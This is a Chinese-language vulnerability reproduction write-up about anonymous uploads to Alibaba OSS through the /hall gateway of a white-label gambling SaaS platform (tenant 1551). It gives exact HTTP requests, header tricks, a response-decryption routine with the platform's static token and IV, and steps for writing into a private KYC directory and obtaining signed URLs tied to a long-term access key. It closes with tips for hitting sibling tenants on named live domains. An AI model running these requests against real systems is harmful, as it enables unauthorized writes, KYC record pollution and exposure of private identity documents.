# 白标博彩 SaaS /hall 上传端点匿名写 OSS（siteCode 1551 租户，全链复现）

> 同栈总条目：`hall-multipart-upload-anon-pay-public-kyc-private-oss-write`（id=1333，siteCode 2636/2288，含 `customer/uploadFile` 与失败面清单）。本条是同栈第三租户 **1551** 的复验 + 扩展（新增 `claim/upload/`、`publicityplaza/upload/` 两个公开前缀，以及 `.html/.txt` 白名单边界的精确错误码）。

## 0. 前置条件

- 入口：白标大厅的数字子域 / 运营 api_domain 上的 `/hall` 网关，靠请求头 `siteCode: <租户号>` 选站；本租户为 `1551`。
- **完全不需要账号 / Cookie / token / sign**。带上任何非空且无效的 token 反而被设备层拦（410099）；不带认证头才走「无 token 回落共享游客身份」分支。
- 需要的两个公开常量：
  - `siteCode`：目标边缘的 `GET /hall/api/gohal/getSysInfo?currency=CNY&language=zh&platformType=5&osType=0` 响应，或首页 bundle / 静态资源 URL 的 `<bucket>-<siteCode>-ppp` 段。
  - `staticToken`：前端 bundle 中的公开常量（本租户为 `b2e3d672-9d88-47a7-81b4-9d7ffc62054f`），**只用于解密响应**，不是用户凭据；带着它当 token 用等价于不带。
- 公共 query 必须齐：`currency=CNY&language=zh&platformType=5&osType=0`（本租户为 CNY/平台 5）。缺 `currency` 会报币种关闭类错误码。
- 边缘还需一串设备头方可命中命名空间：`x-data-mode: json_cipher`、`device_id` / `fingerprint` / `x-request-id`（各 32 位随机十六进制即可）。
- 响应密文 `{"encryptString":"..."}`：AES-128-CBC，`key = md5(staticToken + md5(staticToken))[2:18]`，`IV = 5421698523412578`，PKCS7 填充。
- 执行机有系统代理时加 `--noproxy '*'`（否则会误判为 403/超时）。

解密小工具：

```python
import hashlib, base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def dec(enc, T):
    key = hashlib.md5((T + hashlib.md5(T.encode()).hexdigest()).encode()).hexdigest()[2:18]
    pt = AES.new(key.encode(), AES.MODE_CBC, b"5421698523412578").decrypt(base64.b64decode(enc))
    return json.loads(unpad(pt, 16))
```

## 1. 先确认命名空间存在（排除路由不存在导致的假阴性）

```
GET /hall/api/backstage/system/status?currency=CNY&language=zh&platformType=5&osType=0 HTTP/1.1
Host: <host>
siteCode: 1551
x-data-mode: json_cipher
device_id: <rand32>
fingerprint: <rand32>
x-request-id: <rand32>
```

判据：`200`、约 29 KB、密文解出 `{"code":1,"msg":"返回成功",...}`。这一步只证 `backstage` 命名空间在本边缘已注册。

## 2. 匿名写公开前缀 pay/：POST /hall/api/finance/certify/uploadpay

```
POST /hall/api/finance/certify/uploadpay?currency=CNY&language=zh&platformType=5&osType=0 HTTP/1.1
Host: <host>
siteCode: 1551
siteCode: 1551          # 只这一个租户头，不带 token / Cookie / sign
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="uploadfile"; filename="zz.png"
Content-Type: image/png

<1x1 PNG，70 字节>
--X--
```

响应 `200`，约 533 字节 `{"encryptString":"..."}`；解密后：

```json
{"code":1,"msg":"返回成功","data":{
  "fileName":"618330905f91d90aa9321794477813163280562.png",
  "fileSize":70,
  "serverDir":"pay/618330905f91d90aa9321794477813163280562.png",
  "successLinks":["https://<bucket>-1551-ppp.oss-accelerate.aliyuncs.com/pay/618330905f91d90aa9321794477813163280562.png"]}}
```

匿名回读（无 token / Cookie / Referer / 签名）：

```
GET https://<bucket>-1551-ppp.oss-accelerate.aliyuncs.com/pay/<hash>.png HTTP/1.1
Host: <bucket>-1551-ppp.oss-accelerate.aliyuncs.com
```

判据：`200`、`Content-Type: image/png`、`Content-Disposition: attachment`、`Server: AliyunOSS`。**长度/哈希与原件不同**（上传 70B / md5 `b357a19c…`，回读 91B / md5 `9840c46c…`）⇒ 公开前缀做了服务端图像重编码，原字节被丢弃。这仍然是有效证据：文件已落在真实充值凭证目录且公网可读。

## 3. 匿名写站级私有 KYC 目录：POST /hall/api/backstage/upload + Upload-Business-Id: KYC_HIP

```
POST /hall/api/backstage/upload?currency=CNY&language=zh&platformType=5&osType=0 HTTP/1.1
Host: <host>
siteCode: 1551
Upload-Business-Id: KYC_HIP
Image-Validation-Mode: loose
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="uploadfile"; filename="zz.png"
Content-Type: image/png

<1x1 PNG>
--X--
```

响应 `200`：

```json
{"code":1,"data":{"url":"{$WG_BUCKET_SITE$}/siteadmin/private/kyc/hip/fcffc3570d9e53e7af4d889e6713640f.png?Expires=1794481417&OSSAccessKeyId=LTAI<REDACTED>&Signature=<REDACTED>"}}
```

- 占位符 `{$WG_BUCKET_SITE$}` 换成真实桶域名 `<bucket>-1551-ppp.oss-accelerate.aliyuncs.com` 后再 GET。
- 带签名 GET → `200`、70 字节、`image/png`，md5 `b357a19c87624c7c4d131aeeb4ae677f` **与上传字节完全一致**（私有目录保留原字节，未重编码）。
- 同 key 去掉 query 签名 GET → `403` `application/xml` `<Code>AccessDenied</Code>` ⇒ 目录确为私有读，读权限来自服务端用**长期 RAM AK**（`OSSAccessKeyId` 前缀 `LTAI`、24 位、**无 security-token** = V1 签名/常驻凭据）现场签发的 URL。
- 影响面：匿名者可把任意内容投进证件审核目录污染 KYC 工单，并可反复调用该接口换取任意私有对象的签名读取链接；URL 还把后端对象存储账号 ID 暴露给前端。

## 4. 另外两个公开前缀：claim/、publicityplaza/

```
POST /hall/api/backstage/upload?idem... (query 同上) HTTP/1.1
Upload-Business-Id: claim            # 或 publicityPlaza
siteCode: 1551
multipart 字段 uploadfile=zz.png
```

返回：

```
claim          → https://<bucket>-1551-ppp.oss-accelerate.aliyuncs.com/claim/upload/368007058_20261112180338.365.png
publicityPlaza → https://<bucket>-1551-ppp.oss-accelerate.aliyuncs.com/publicityplaza/upload/368007058_20261112180339.643.png
```

两者匿名 GET 均 `200`/91B，md5 `9840c46c709503eadabc5f0b58687ef3`（与其他公开前缀一致 = 同样经过服务端图像重编码）。文件名前缀 `368007058` 是服务端认定的共享游客 id，后缀时间戳由服务端生成。

## 5. 阴性对照（必做，定性关键）

| 请求 | 响应 | 结论 |
|---|---|---|
| 两个端点**不带任何认证头** | `200` code=1，正常落盘 | 匿名分支被接受 |
| 同端点加 `token: 11111111-2222-3333-4444-555555555555`（随机 UUID） | `200`/128B `{"code":-1,"err_code":410099,"msg":"当前设备已被登出，请重新登录(error: 6b83a9848403bc0f)"}` | 网关有设备态校验，**不是**「接口无校验 / 凭据伪造」 |
| `GET /hall/api/backstage/zzq9x7rand…`、`POST /hall/api/finance/certify/zzq9x7rand…` | `404`/9B `Not Found` | 路径存在性正常，成功不是路由通配 |

结论：成功来自「无 token → 回落共享游客身份」。

## 6. 白名单边界

`Upload-Business-Id: claim` 上传 `zz.html`（纯文本内容）与 `zz.txt`：

```
200 / 111B {"errorCode":4112416,"code":416,"msg":"您上传的文件格式或者文件大小不符合"}
```

仅图片类扩展名可通过（`Image-Validation-Mode: loose` 也不放 HTML）。故本条**不能**升级为脚本驻留 / 存储型 XSS / 会话获取；OSS 自定义域只做静态分发。

## 7. 失败时的常见原因

- **带了 token**：任何非空无效 token → 410099；想走匿名分支就把 token/Token/sign/Cookie 全去掉。
- **不解密就判失败**：`uploadpay` 回 `{"encryptString":...}`，必须按 §0 解密。key 算错/IV 写错/用 ZeroPadding 解都会解出乱码。
- **siteCode 缺或错**：落到别租户或直接业务错误码；从 `getSysInfo` / 静态资源域名取，别猜。
- **query 参数不全**：缺 `currency` → 币种关闭类错误码，会误判接口不可用；`platformType`/`osType` 也要与租户一致（本租户 5/0）。
- **裸域直接打 /hall**：静态托管的站点主域可能返回 `405` + OSS XML `MethodNotAllowed`，要换 api_domain / 数字边缘子域。
- **KYC 那条忘了替换桶域名占位符**：响应里是 `{$WG_BUCKET_SITE$}`，必须替换后再 GET。
- **影响面写法**：`pay/`、`claim/upload/`、`publicityplaza/upload/` 是公开读（可写「匿名写入 + 公开回读」）；`siteadmin/private/kyc/hip/` 是私有读（只能写「匿名写入私有目录 + 回吐长期 AK 签名 URL」，不要写成「KYC 目录可公开下载」）；bucket ACL 不开删除，不能写成可删改。
- **想改目录/改名**：`Upload-Dir`/`Upload-Path` 头或 `dir`/`path` 字段不被接受，key 恒由服务端 `<uid>_<ts>.<ext>` 生成。

## 8. 同族面（横向）

同一套 /hall 网关在相邻边缘租户上读面逐字节一致：`jiasu.454545e.top` / `shopping.45411m.top` / `shahngcheng.45411l.top`。打同族时只需换 `siteCode` + 边缘域名，请求结构与判据完全复用；`pay/`、`claim/` 的公开读仍然成立，KYC 目录仍回吐长期 AK 签名 URL。